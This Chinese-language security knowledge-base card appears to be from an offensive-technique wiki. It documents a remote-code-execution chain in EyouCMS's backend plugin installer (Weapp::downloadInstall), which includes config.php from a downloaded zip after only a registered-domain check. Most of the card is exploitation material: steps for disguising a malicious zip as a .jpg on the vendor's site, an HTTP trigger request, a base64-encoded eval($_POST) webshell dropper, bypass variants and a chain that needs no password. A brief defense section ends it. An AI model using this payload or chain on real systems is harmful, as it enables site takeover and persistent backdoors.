---
id: web-php-file-inclusion-eyoucms-weapp-downloadinstall-include-config
title: EyouCMS 后台插件安装 downloadInstall：从 eyoucms.com 域下载 zip 解压后 include 包内 config.php，借官方站点上传承载恶意包 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: eyoucms-weapp-downloadinstall-remote-zip-include-config
tags:
- php
- eyoucms
- cms
- plugin-install
- file-inclusion
- zip
- domain-allowlist
- backend
- webshell
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1087
  verified_at: '2026-12-12T19:10:15+08:00'
  notes: 已对照原文全文与17张图核对；GetUrlToDomain校验eyoucms.com注册域、下载解压、include config.php后执行先于返回值校验均与原文一致；官网承载恶意包步骤原文未实测（图13为新用户限制提示），卡内confidence medium已注明；dedup候选均为related非同链；无比赛名与泄漏字段
url: /docs/web/php/file-inclusion/web-php-file-inclusion-eyoucms-weapp-downloadinstall-include-config/
draft: false
kb_aliases:
- EyouCMS 插件安装 getshell
- Weapp downloadInstall
- 云插件下载链接出错
- GetUrlToDomain 域名校验
- 插件 config.php include
- 官方站点上传承载恶意 zip
- 重命名 zip 为 jpg 绕过上传
---

## 一句话结论

EyouCMS 后台 `Weapp::downloadInstall` 处理云插件安装时，只校验下载 URL 的 host 注册域必须为 `eyoucms.com`，随后把远端 zip 下载到 `uploads/tmp/`、解压、并对包内 `weapp/<插件>/config.php` 执行 `include()`；攻击者取得后台会话后，把恶意 config.php 打进 zip，再把 zip 伪装成图片上传到厂商官方站点（`*.eyoucms.com` 的子域/路径）取得同域 URL，即可通过域名校验，服务器下载解压包含时执行任意 PHP，落盘一句话 getshell。

## 原理

- **入口与校验**（`application/admin/controller/Weapp.php` 的 `downloadInstall`）：
  ```php
  $parse_data = parse_url($url);
  if (empty($parse_data['host']) || GetUrlToDomain($parse_data['host']) != 'eyoucms.com') {
      $this->error('该云插件下载链接出错！', url('Weapp/plugin'));
  }
  ```
  校验的是 `parse_url` 出的 host 经 `GetUrlToDomain()` 归一化后的注册域，因此 **`www.eyoucms.com` 等任何 `eyoucms.com` 子域都算合法**；文章未给出 `GetUrlToDomain` 实现，从校验语义推断为取注册域/主域。
- **下载与解压**：URL 通过后，代码用 `downloadFile($url, $savePath, $fileName)` 把远端内容保存为 `uploads/tmp/<admin_id>-<随机>.zip`（不校验响应 Content-Type，按 zip 文件名落盘），`ZipArchive::extractTo` 解压到同名目录，`glob` 找到 `weapp/*` 下的插件目录，取 `config.php` 路径。
- **include 即代码执行**：
  ```php
  $configdata = include($configfile);   // $configfile = 解压目录/weapp/<插件名>/config.php
  if (empty($configdata) || !is_array($configdata)) { /* 报错并清理临时目录 */ }
  ```
  `include` 一个 PHP 文件会先执行其中全部代码，再取其返回值；即使 config.php 不返回数组、随后被判定“插件不符合标准”并清理临时目录，`include` 时刻的恶意 PHP 已经执行完毕——危害发生在校验结果之前。
- **域名校验的真实绕过点**：不在目标服务器，而在厂商自己的站群。EyouCMS 官网（`www.eyoucms.com`）带用户内容上传功能（问答/评论处可上传文件），上传后返回形如 `https://www.eyoucms.com/uploads/allimg/230412/123112308445612344.jpg` 的同域 URL。把恶意 zip 的内容重命名为 `.jpg`（或按该站点接受的图片扩展名提交，内容保持 zip 格式）上传，拿到同域 URL；下载端只按内容识别 zip（`ZipArchive::open`），扩展名是 `.jpg` 不影响解压——于是攻击者内容借助受信域“洗白”通过域名白名单。
- **为什么能落地为稳定 webshell**：包内 config.php 被包含时执行的可控代码可把一句话写入 Web 可访问目录（原文为相对站点根写入 `./uploads/allimg/shell.php`），该 shell 独立于被清理的临时插件目录，随后用蚁剑连接即可。
- **原文状态**：作者演示了“把恶意 config.php 放入解压路径 → 访问插件页面触发 include → 生成 uploads/allimg/shell.php → 蚁剑连接”的完整执行链，但未能在官网成功上传（新注册用户需等待 1 天），官方站点承载恶意包这一步为方案推断而非实测；`GetUrlToDomain` 实现也未给出，故本卡 confidence 定为 medium。

## 触发条件

- 目标为存在 `admin/controller/Weapp.php::downloadInstall` 云插件安装逻辑的 EyouCMS（原文分析环境 v1.5.1 仅为测试环境版本，原文未标注受影响区间）。
- 攻击者持有后台会话（弱口令、session 伪造等，参考 `[[web-php-eyoucms-get-token-session-name-intval-md5-admin-bypass]]`）；`downloadInstall` 受后台 `Base::_initialize` 登录与 `check_priv` 约束。
- 目标服务器可出网访问 `eyoucms.com` 域；PHP 启用 ZipArchive，`allow_url_fopen`/下载函数可用，`uploads/tmp/` 可写。
- 能在 `eyoucms.com` 的某个子域/路径上让任意 zip 内容以 URL 形式落地（官方站点用户上传区、被控子域、开放重定向到 zip 等）。

## 利用步骤

1. 先取得后台会话并确认插件页面可达（原文入口为后台“插件应用/云插件”页面，方法 `c=Weapp&a=downloadInstall`，参数名按代码中的 `$url` 推断）。
2. 构造恶意 zip：
   ```text
   evil.zip
   └── weapp/
       └── demo/
           └── config.php
   ```
   `config.php` 内容为可控 PHP，例如在 include 时把一句话写到 Web 目录：
   ```php
   <?php file_put_contents("./uploads/allimg/shell.php", base64_decode("PD9waHAgcGhwaW5mbygpO0BldmFsKCRfUE9TVFttb3Z4XSk7Pz4=")); ?>
   ```
3. 到官网（`www.eyoucms.com`）的用户内容上传入口，把 `evil.zip` 按站点允许的图片扩展名（如 `.jpg`）上传，记录返回的同域 URL。
4. 在后台触发 `downloadInstall`，让 `url` 指向该同域 URL；服务端下载（内容仍被识别为 zip）→ 解压 → `include` config.php。
5. 访问 `http://target/uploads/allimg/shell.php` 验证执行（原文为 phpinfo，显示 PHP 7.3.4），再用蚁剑连接一句话。
6. 清理：删除生成的 shell 与临时目录，恢复站点。

## PoC

```http
GET /login.php?m=admin&c=Weapp&a=downloadInstall&url=https://www.eyoucms.com/uploads/allimg/<日期>/<文件>.jpg HTTP/1.1
Host: target
Cookie: <后台管理员会话>
```

```php
<?php
// evil.zip 内 weapp/demo/config.php —— include 时执行
file_put_contents("./uploads/allimg/shell.php", base64_decode("PD9waHAgcGhwaW5mbygpO0BldmFsKCRfUE9TVFttb3Z4XSk7Pz4="));
// 解码后: <?php phpinfo();@eval($_POST['movx']);?>
```

```text
# 触发 include 后访问
http://target/uploads/allimg/shell.php   -> PHP 信息页 / 蚁剑可连
```

说明：请求方法/参数名按原文代码与后台路由推断，原文未贴完整请求；官网承载步骤原文未实测。

## 变体与关联

- **域名白名单绕过变体**：任何允许向 `eyoucms.com` 子域上传内容的入口都可用（论坛附件、头像、备份文件、开放重定向）；若 `GetUrlToDomain` 对无点 host 或 IP 处理不严，还可尝试 `host` 伪造类输入（本卡未讨论）。
- **承载包格式**：能让下载端拿到 zip 字节即可，扩展名/Content-Type 不影响 `ZipArchive`；可在 zip 前拼接图片头做图片-压缩包多格式文件以通过图片内容校验。
- **同类后台插件下载/解压链**：`[[web-php-rce-jizhicms-plugin-update-download-unzip-webshell]]`（任意 `download_url` 下载 zip 解压落 webshell）、`[[web-generic-file-upload-ebuycms-weapp-zip-install-htaccess-overwrite]]`（同族 CMS 的插件 ZIP 递归复制覆盖 .htaccess）；本卡差异在于“域名白名单 + include 包内 config.php”且借助厂商官方域承载攻击内容。
- **前置链**：`[[web-php-eyoucms-get-token-session-name-intval-md5-admin-bypass]]` 可无口令取得后台会话，与本卡组成“前台 session 伪造 → 后台插件安装 include → RCE”的完整无口令链。

## 检测与防御

- **修复**：校验不能只比注册域——固定协议与完整 host、白名单精确匹配官方分发域名，并校验证书；插件包必须验签（哈希/签名）后再解压；绝不 `include` 来自网络的包内文件，改为解析受信的清单格式（JSON/数组文件用 `json_decode`/`parse_ini_file`，不执行代码）。
- **加固**：解压目录移出 Web 根或禁止 PHP 执行；解压前校验每个 entry 路径；插件安装限制为可信管理员并记录审计；官网用户上传区对文件内容做真实类型校验，避免成为“同域内容宿主”。
- **检测**：`Weapp/downloadInstall` 的 `url` 指向 `eyoucms.com` 但不属于官方分发路径/扩展名可疑（如 `.jpg` 内含 zip）；`uploads/tmp` 下新增 zip 与解压目录；紧接着 `uploads/` 等目录出现新 `.php` 文件；对 no-referer 的后台插件安装请求与随后的 shell 访问做关联告警。
